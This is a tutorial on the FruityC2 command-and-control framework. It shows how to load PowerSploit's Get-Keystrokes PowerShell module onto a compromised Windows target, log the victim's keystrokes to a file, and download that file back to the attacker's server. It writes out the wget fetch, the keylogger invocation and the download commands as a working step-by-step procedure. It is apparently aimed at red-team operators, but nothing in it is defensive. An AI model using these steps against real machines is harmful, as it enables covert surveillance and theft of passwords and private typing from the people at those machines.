On this tutorial I will show you how you can import and use external PowerShell modules. Before to use a module/script this needs to be added to FruityC2 modules folder. 

For this example, I will use **Get_Keystrokes.ps1** from PowerSploit repo.
https://raw.githubusercontent.com/PowerShellMafia/PowerSploit/master/Exfiltration/Get-Keystrokes.ps1

But of course, these steps will apply for any PowerShell script or module. You just need import the module in the context of the targeted machine, read the documentation of the module/script, and use it in the same way than a normal shell.

**Note**: For now, this can only be used with PowerShell agents, and it will not work with the Python and .NET agents.

<br>
Adding the module/script is very simple, just put the file inside [FruityC2]/modules folder. 
(be sure that you downloaded the raw file)

`root@FruityC2:/root/FruityC2/modules# wget https://raw.githubusercontent.com/PowerShellMafia/PowerSploit/master/Exfiltration/Get-Keystrokes.ps1`

Then we can access the available modules, and we will see that the file is there for being used. Remember that first we need to click on a target.

<img src="https://imgur.com/KSFBPDK.png" w-idth="760">

<br><br>
To use the module, click on the left icon (not on the name, as clicking on the name execs the script instead of importing it). You can see a message saying “Import Completed”.

<img src="https://imgur.com/ULNaJ0x.png" w-idth="760">

<br><br>
After importing the module, we can use any functions included in the module as these will be in the context of the selected target. To use these functions we just need to start with the command “**powershell**” followed by the function and parameters that we want to use. I will write the captured keystrokes in c:\Temp\key.txt (on the targeted machine) but of course you can use any location.

Powershell Get-Keystrokes –LogPath c:\Temp\key.txt

<img src="https://imgur.com/QcL4jXT.png" w-idth="760">

<br><br>
Simple test, open notepad (or whatever you want) on the target and write something there.

<img src="https://imgur.com/2K00P7r.png" w-idth="760">

<br><br>
To get the file containing the keystrokes, go to the folder where the file is located and write the command “**download**” followed by the name of the file.

`cd c:\Temp`
`download key.txt`

<img src="https://imgur.com/KMOMV5W.png" w-idth="760">

<br><br>
After obtaining the file from the compromised machine, we can access it from the **Downloads** icon, or we can go to the folder: **[FruityC2]/data/downloads/**

<img src="https://imgur.com/GJsV2I3.png" w-idth="760">

